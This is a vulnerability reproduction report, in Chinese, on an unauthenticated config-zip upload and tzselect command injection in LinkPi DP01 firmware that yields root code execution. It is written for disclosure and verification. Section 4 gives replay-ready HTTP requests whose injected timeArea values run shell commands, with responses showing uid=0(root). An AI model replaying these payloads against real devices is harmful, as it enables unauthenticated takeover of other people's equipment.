# VULN-uploadconf-tzselect-rce —— LinkPi DP01 20260930 `uploadConf.php` 未认证 zip 上传 + `tzselect` 命令注入（root RCE）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi DP01（HiSilicon SS524V100，ARM32），固件 build **20260930**
  （镜像 digest：`sha256:70937f115c187b854f37d882c9a1d07892a0ae7eb46e06d30d47be66ad912e18`）
- 组件：`/link/webflex/link/upd/uploadConf.php` + `/link/shell/util/tzselect`（或同类脚本）
- 根因：
  - `uploadConf.php` 未鉴权即接受 zip 上传并解到 `/link/config/`；随后用请求里的 `timeZone` 等参数调用 tzselect 脚本（命令拼接），未转义。
  - zip 内容可覆盖 `/link/config/` 下任意文件。
- 触发：未认证 `POST /link/upd/uploadConf.php` 上传含 `misc/timezone/tzselect.json`（或注入字段）的 zip + 注入参数 → `GET /config/rce_conf.txt` 读回 `uid=0(root)`。
- 可观察现象（实测）：
  - `uploadConf.php` 返回 `{"isSuccess":true}`；`GET /config/rce_conf.txt` 返回 `uid=0(root)`。
  - 容器内 `/proc/net/tcp` 显示来自 192.168.65.1 的 :80 连接。
- 证据：`evidence/VULN-uploadconf-tzselect-rce.pcap`（76 帧，sha256 `77cf463cbad3a4278fa12f0dcb920f6984914f3ba5aea9f003ba1023f1720e6d`）、`poc/VULN-uploadconf-tzselect-rce.py`、本报告
- 估计严重度：9.8（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）

## 2. 前置条件与边界

- 需要的配置：无（`/link/update` 0777、`/link/config` 0775，出厂即存在；busybox `unzip` 可用）。触发条件：访问 Web 端口 80。
- 顺带影响（同一端点，未单独出条目）：未认证覆盖 `/link/config/` 下任意文件（zip 内容直接解到 `/link/config/`）；zip 内若含 `auto/root.cron` 会被 `cp -a` 到 `/var/spool/cron/crontabs/root`（容器内 crond 未启动，该持久化路径未实测）。
- busybox `unzip` 是否允许 `../` 越界未测（本次只用包内 `misc/timezone/tzselect.json` 正路径）。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-encd1-20260930.zip`（234,664,159 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/SS524/rootfs/rootfs-encd1-20260930.zip`，
  Last-Modified 2026-10-29 08:31:09 GMT）
  - zip sha256：`c56a6f61845a231247a66911bb3dda841a2690570b7c86c34912fba475089bbb`
  - zip 内除 `rootfs.ext4` 还有 `kernel`（4,645,761 字节）、`u-boot.bin`（512,662）、
    `record.ext4`（104,797,676）、`lcd.bin`/`led.bin`/`logo.bin`/`logo.jpg`/`oled_update.bin`/
    `update.bin`/`update.jpg`/`config`（均未用于本容器）
  - `rootfs.ext4`（Android sparse ext4，462,556,444 字节，磁盘 441.1 MiB；输出块 256000 × 4096 = 1000 MiB）
    sha256：`c15f21ec9f48364d19e054c1e6222543681fb41eb1f99e6da34a16b3c062d425`
  - sparse→raw（自写 `sparse_to_raw.py`，Android sparse v1.0 解析）后 raw ext4（1,048,576,000 字节）
    sha256：`e250dc171652a3f63a237fa9f9226c4d38d30fe8cb08612fc241abeb90a5abe5`
  - 解包：`debugfs -R "rdump / extracted/rootfs" rootfs.raw`（e2fsprogs 1.47.4，macOS 上 chown 被忽略，
    权限位保留；`var/run/crond.reboot` 原 inode 模式为 000，chmod 644 以便 docker build 读取）
  - 文件核对（`diff -rq` 对比 ENC1V3 20260930 的 ext4 rootfs）：整个 rootfs 仅以下文件不同 ——
    `link/config/{board,config,group,hardware,netManager}.json`、`link/config/default/{board,config,group,hardware,netManager}.json`、
    `link/config/edid/edid.bin`、`link/config/fac`、`link/script/developer/.git/{index,logs/HEAD}`，
    另多 `link/shell/init/resetGSV6127.sh`（两行写 `/sys/class/gpio/gpio102/value` 的 GPIO 电平脚本）；
    `/link/webflex`（全部 PHP）、`/link/bin`、`/usr/nginx`、`/usr/php`、`/bin/busybox` **逐字节一致**
    （`Monitor` sha256 `fce2a421838ab79d1615a8cffb8945983825fec7db376dd871825697d783e7a3`、
    `NetManager` `5bb9f864c4892cf26bef3a009df2c72e6cdb046dd046953faa2a79f92c909a54`、
    `nginx` `07fcb15fee0e53fe461365d83c4f174a5c5daa6b3be8e232f799988300169c99`、
    `php-fpm` `b1f36ba34be0c9ba760af048c05e4d059fe732a46d4056e76a4758ea78f445fc`、
    `busybox` `79d3b22d0beeb40cbb2b5dc6a59b49b3c2ae014f4df1a7d0b8c0dd6b04d19224`）
    → Web 层 20 条既有 VULN 根因原样存在（`link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`）。
- **镜像**：`linkpi-dp01:20260930`（完整镜像名带配置的 image_prefix，MANIFEST 中为脱敏 tag）
  - 镜像 digest：`sha256:70937f115c187b854f37d882c9a1d07892a0ae7eb46e06d30d47be66ad912e18`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样内容；ARM32 二进制用 `qemu-arm-static` 运行；
    `/hostbin/busybox`（arm64 静态）做入口与 healthcheck。
  - 启动方式：`docker run -itdP <image>`（仅发布容器 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）
  - 厂商二进制与配置未改（与设备 `/link/shell/init/service.sh` 一致）：
    `/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`；
    `/usr/nginx/sbin/nginx -p /usr/nginx`；入口脚本导出 `LD_LIBRARY_PATH=/usr/qt/lib:/usr/local/lib:/usr/lib`
    （即厂商 `/etc/profile` 的值）。
  - 实测服务：nginx/1.22.1 + nginx-http-flv-module **1.2.4**（`/stat` XML
    `<nginx_http_flv_version>1.2.4</nginx_http_flv_version>`）、PHP/8.0.28（响应头）、php-fpm 以 root（`-R`）。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测
    `VERIFY_IMAGE: PASS`（/login.php -> HTTP 200，title LinkPi）。
- **与 ENC1V3 20260930 的差异**（迁移对照用）：
  1. 芯片相同（SS524V100 / ARM32 EABI5），rootfs 布局相同（Android sparse ext4 1000 MiB）；
  2. 板级配置不同（DP01 = 型号 `ENCD1`）：`board.json` 的 `interfaceV.DP` 为 `GSV6127`（mipi，protocols `DP`，
     dstFramerate 60），`interfaceA` 为 `DP`（IT6801，2 声道，did 1）+ `HDMI-OUT` + `Line-In`/`Line-Out`（ES8388）；
     `hardware.json` 的 `model`/`fac` 为 `ENCD1`、输入为 `DP`、`extraVo=VGA`、`maxInput/maxOutput=4K30`、
     `gpio.name=gpio2_4` / `gpio.mux=bspmm 0x102F0050 0x1200` / `gpio.index=20`（`gpio.type` 仍为 `sysfs`）；
     `config.json` 有 10 条通道（`DP`(vi, enabled) / `USBCam` / `Net1`..`Net4` / `File` / `ColorKey` / `Image` / `Mix`）；
     `group.json` 的 `type` 为 `ENCD1`；`netManager.json` 的 `gw` 为 `eth1`（ENC4S 为 `eth0`）；有 `/link/config/led`
     （16 灯矩阵配置，与 ENC1V3 同）；
  3. BusyBox 同为 **v1.31.1**（ENC1 为 1.20.2）——`tar` 拒绝符号链接成员；
  4. `/link/bin/Monitor` 与 ENC1V3/ENC4S 同构建（sha256 相同，`RPC::initRPC` 只注册 `remote` 对象，
     `JsonRPCServer::call` 的空指针解引用路径仍在，见 `VULN-jsonrpc-null-deref-dos`）；
  5. 其余 daemon 集合与 ENC1V3 一致（Encoder/NetManager/PortCtrl/mqtt/PTZ/Monitor/OLED/Logger/sls/frpc/rtc/Scriptor）。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh`/`app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无（镜像未改，不需要 docker exec / watcher）；触发产生的落盘都是漏洞自身效果。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_dp01_20260930 linkpi-dp01:20260930
PORT=$(docker port linkpi_dp01_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
bash $KIT/scripts/repro-verify.sh poc/VULN-uploadconf-tzselect-rce.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-uploadconf-tzselect-rce \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 17 | `GET /config/rce_conf.txt` | 404 | 153 |
| 30 | `POST /link/upd/uploadConf.php` | 200 |  |
| 43 | `GET /config/rce_conf.txt` | 200 | 39 |
| 56 | `POST /link/upd/uploadConf.php` | 200 |  |
| 69 | `GET /config/rce_src.txt` | 200 | 2700 |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：未登录访问 Web UI

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-ee0d717fd97b93ef42b7160b
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=648bdf3f239acec7d3c6407a1158258f; path=/
Location: /login.php
```

### 第 2 步：对照：触发前 `GET /config/rce_conf.txt` → 404

```http
GET /config/rce_conf.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-ee0d717fd97b93ef42b7160b
Connection: close
```

**关键响应**：

```http
HTTP/1.1 404 Not Found
Content-Type: text/html

<html>
<head><title>404 Not Found</title></head>
<body>
<center><h1>404 Not Found</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 3 步：触发：未认证 `POST /link/upd/uploadConf.php`（multipart，configs.zip 里 `misc/timezone/tzselect.json` 的 `timeArea` 注入）

```http
POST /link/upd/uploadConf.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 409
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: multipart/form-data; boundary=----vuln71ae8c94134242d3bf8434025e14abb6
X-Repro-Nonce: RV-ee0d717fd97b93ef42b7160b
Connection: close

<body 构造（multipart/form-data；各行为 CRLF 换行，<bnd> 即上面 Content-Type 里的 boundary 值）>
Content-Type: multipart/form-data; boundary=----vuln<bnd>

------vuln<bnd>
Content-Disposition: form-data; name="file"; filename="configs.zip"
Content-Type: application/zip

<configs.zip 内容（zipfile ZIP_DEFLATED）：唯一成员 misc/timezone/tzselect.json
  {"timeArea": "x; id > /link/config/rce_conf.txt; #", "timeCity": "y"}>
------vuln<bnd>--
（完整 409 字节原始 body 见 evidence/VULN-uploadconf-tzselect-rce.pcap；
 zip 由 poc 的 make_configs_zip() 生成）
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

{"isSuccess":true}
```

### 第 4 步：读回：`GET /config/rce_conf.txt` → `uid=0(root)`

```http
GET /config/rce_conf.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-ee0d717fd97b93ef42b7160b
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

uid=0(root) gid=0(root) groups=0(root)
```

### 第 5 步：来源：再上传一次（`timeArea` 写 `/proc/net/tcp` 到 `rce_src.txt`）

```http
POST /link/upd/uploadConf.php HTTP/1.1
Accept-Encoding: identity
Content-Length: 425
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: multipart/form-data; boundary=----vuln595c2c9543db4515a9d9de6218668d73
X-Repro-Nonce: RV-ee0d717fd97b93ef42b7160b
Connection: close

<body 构造（multipart/form-data）> —— 与上一步同结构，仅 timeArea 换成
  "x; cat /proc/net/tcp > /link/config/rce_src.txt; #"
（完整 425 字节原始 body 见抓包；zip 由 make_configs_zip() 生成）
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8

{"isSuccess":true}
```

### 第 6 步：读回：`GET /config/rce_src.txt`

```http
GET /config/rce_src.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-ee0d717fd97b93ef42b7160b
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
   7: 0100007F:B432 0100007F:2328 01 00000000:00000000 00:00000000 00000000     0        0 454182165 2 0000000034e87ae6 20 0 0 10 -1
  10: 0B0011AC:0050 0141A8C0:6D1B 01 00000000:00000000 00:00000000 00000000     0        0…
```

## 5. 判定依据（证据）

- `evidence/VULN-uploadconf-tzselect-rce.pcap`：**76 帧**；sha256 `77cf463cbad3a4278fa12f0dcb920f6984914f3ba5aea9f003ba1023f1720e6d`
- nonce：`RV-ee0d717fd97b93ef42b7160b`（MANIFEST 同名；PCAP 原始字节出现 **6** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57687`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php redirects to login (session gate exists): HTTP 302 Location='/login.php'` |
| PASS | `control: GET /config/rce_conf.txt is 404 before trigger: HTTP 404` |
| PASS | `trigger: POST /link/upd/uploadConf.php unauthenticated archive upload accepted: HTTP 200 body='{"isSuccess":true}'` |
| PASS | `readback: GET /config/rce_conf.txt shows command output as root: HTTP 200 body='uid=0(root) gid=0(root) groups=0(root)'` |
| PASS | `source: request arrives from non-loopback client (container /proc/net/tcp): HTTP 200/200 established on :80 -> [('172.17.0.11', 80, '192.168.65.1', 27931)]` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- zip 内 `../` 越界。
- `auto/root.cron` 持久化路径。
- **扩展检索**：本轮是多 CVE/多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- ENC1 同源交付（代码级分析、源码行号、完整同类列表）：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-uploadconf-tzselect-rce.md`
